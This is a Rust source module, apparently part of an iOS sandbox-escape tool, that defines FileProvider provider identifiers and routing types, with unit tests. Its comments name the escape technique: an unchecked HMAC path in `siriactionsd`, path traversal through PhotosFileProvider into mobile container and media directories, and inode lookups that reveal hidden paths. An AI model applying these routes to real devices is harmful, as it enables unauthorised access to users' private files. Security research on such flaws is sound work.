//! FileProvider identifiers and provider routing.
//!
//! A FileProvider identifier selects which provider serves a file. The escape
//! swaps the `provider`/`domain`/`item` components while keeping the HMAC blob
//! real, because `siriactionsd` resolves the blob on a path that never checks
//! it.

use serde::{Deserialize, Serialize};

/// Well-known FileProvider identifiers used by the escape routes.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Provider {
    /// `com.apple.Photos.PhotosFileProvider` — vulnerable to path traversal
    /// out of its own tree into `/private/var/mobile/Containers` and
    /// `/private/var/mobile/Media`.
    Photos,
    /// `com.apple.FileProvider.LocalStorage` — resolves `fid=<inode>` via
    /// `fsgetpath`, covering paths the sandbox hides.
    LocalStorage,
    /// `com.apple.CloudDocs.iCloudDriveFileProvider` — iCloud Drive containers.
    CloudDocs,
    /// An arbitrary provider string.
    Custom(String),
}

impl Provider {
    /// The canonical identifier string.
    pub fn identifier(&self) -> String {
        match self {
            Provider::Photos => "com.apple.Photos.PhotosFileProvider".to_string(),
            Provider::LocalStorage => "com.apple.FileProvider.LocalStorage".to_string(),
            Provider::CloudDocs => "com.apple.CloudDocs.iCloudDriveFileProvider".to_string(),
            Provider::Custom(s) => s.clone(),
        }
    }
}

impl std::fmt::Display for Provider {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.identifier())
    }
}

/// A (provider, domain) pair — the routing half of a FileProvider identifier.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProviderDomain {
    /// The provider.
    pub provider: Provider,
    /// The domain within that provider. Empty string for LocalStorage.
    pub domain: String,
}

impl ProviderDomain {
    /// A new provider/domain pair.
    pub fn new(provider: Provider, domain: impl Into<String>) -> Self {
        ProviderDomain {
            provider,
            domain: domain.into(),
        }
    }

    /// The LocalStorage route (empty domain, `fid=<inode>` items).
    pub fn local_storage() -> Self {
        ProviderDomain::new(Provider::LocalStorage, "")
    }

    /// The PhotosFileProvider route (empty domain, traversal items).
    pub fn photos() -> Self {
        ProviderDomain::new(Provider::Photos, "")
    }

    /// The provider identifier string.
    pub fn provider_id(&self) -> String {
        self.provider.identifier()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn provider_identifiers() {
        assert_eq!(
            Provider::Photos.identifier(),
            "com.apple.Photos.PhotosFileProvider"
        );
        assert_eq!(
            Provider::LocalStorage.identifier(),
            "com.apple.FileProvider.LocalStorage"
        );
        assert_eq!(
            Provider::CloudDocs.identifier(),
            "com.apple.CloudDocs.iCloudDriveFileProvider"
        );
    }

    #[test]
    fn provider_domain_constructors() {
        let ls = ProviderDomain::local_storage();
        assert_eq!(ls.provider, Provider::LocalStorage);
        assert_eq!(ls.domain, "");

        let ph = ProviderDomain::photos();
        assert_eq!(ph.provider, Provider::Photos);
    }
}
